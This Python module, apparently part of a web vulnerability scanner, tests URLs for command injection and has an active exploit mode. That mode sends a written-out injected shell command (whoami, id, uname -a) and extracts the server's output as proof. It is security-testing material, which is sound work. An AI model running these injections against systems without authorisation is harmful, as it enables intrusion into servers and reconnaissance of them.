from core.requestor import Requestor
from core.payload_engine import PayloadEngine
from core.utils import logger

class CommandInjector:
    def __init__(self, url):
        self.url = url
        self.requestor = Requestor()
        # Initialize lazily in run() to catch the injected waf flag
        self.payload_engine = None 
        self.vulnerabilities = []
        self.exploit_mode = False
        self.waf_detected = False

    def run(self):
        logger.info(f"Testing for Command Injection on {self.url}")
        
        # Instantiate payload engine now that engine.py has injected the waf flag
        self.payload_engine = PayloadEngine(waf_detected=self.waf_detected)
        payloads = self.payload_engine.get_payloads("cmdi")
        
        for payload in payloads:
            target_url = f"{self.url}{payload}"
            response = self.requestor.get(target_url)
            
            if response:
                # Check for common command output indicating a successful CMDi
                if "root" in response.text or "uid=" in response.text or "www-data" in response.text:
                    risk_level = "Critical"
                    risk_name = "Command Injection (CMDi)"
                    impact = "Attacker can execute arbitrary system commands, leading to full server compromise."
                    evidence = f"Output containing user data (uid/root) found using payload: {payload}"
                    confidence = "High"
                    solution = [
                        "Avoid using system calls (e.g., os.system, exec) with user input.",
                        "Use safer alternatives (e.g., subprocess.run with shell=False).",
                        "Validate and sanitize all user inputs."
                    ]
                    
                    # -----------------------------
                    # ACTIVE EXPLOITATION PHASE
                    # -----------------------------
                    exploit_proof = None
                    if self.exploit_mode:
                        try:
                            # Fire a highly visible, undeniable active payload for Proof of Concept
                            active_payload = "; echo '---EXPLOIT_START---'; whoami; id; uname -a; echo '---EXPLOIT_END---'"
                            exploit_url = f"{self.url}{active_payload}"
                            exploit_response = self.requestor.get(exploit_url)
                            
                            if exploit_response and "---EXPLOIT_START---" in exploit_response.text:
                                raw_text = exploit_response.text
                                start_idx = raw_text.find("---EXPLOIT_START---") + len("---EXPLOIT_START---")
                                end_idx = raw_text.find("---EXPLOIT_END---")
                                exploit_proof = raw_text[start_idx:end_idx].strip()
                                
                                logger.success(f"[!!!] ACTIVE EXPLOIT SUCCESSFUL on {self.url}")
                                logger.info(f"    Extracted System Data:\n{exploit_proof}")
                        except Exception as e:
                            logger.error(f"Active exploit failed during injection: {e}")

                    logger.log_risk(
                        vuln_type="Command Injection",
                        target=self.url,
                        risk_level=risk_level,
                        impact=impact,
                        evidence=evidence,
                        confidence=confidence,
                        solution=solution
                    )

                    result_dict = {
                        "type": "Command Injection",
                        "url": target_url,
                        "severity": risk_level,
                        "risk_name": risk_name,
                        "impact": impact,
                        "evidence": evidence,
                        "confidence": confidence,
                        "solution": solution
                    }

                    if exploit_proof:
                        result_dict["exploit_proof"] = exploit_proof

                    self.vulnerabilities.append(result_dict)

        return self.vulnerabilities
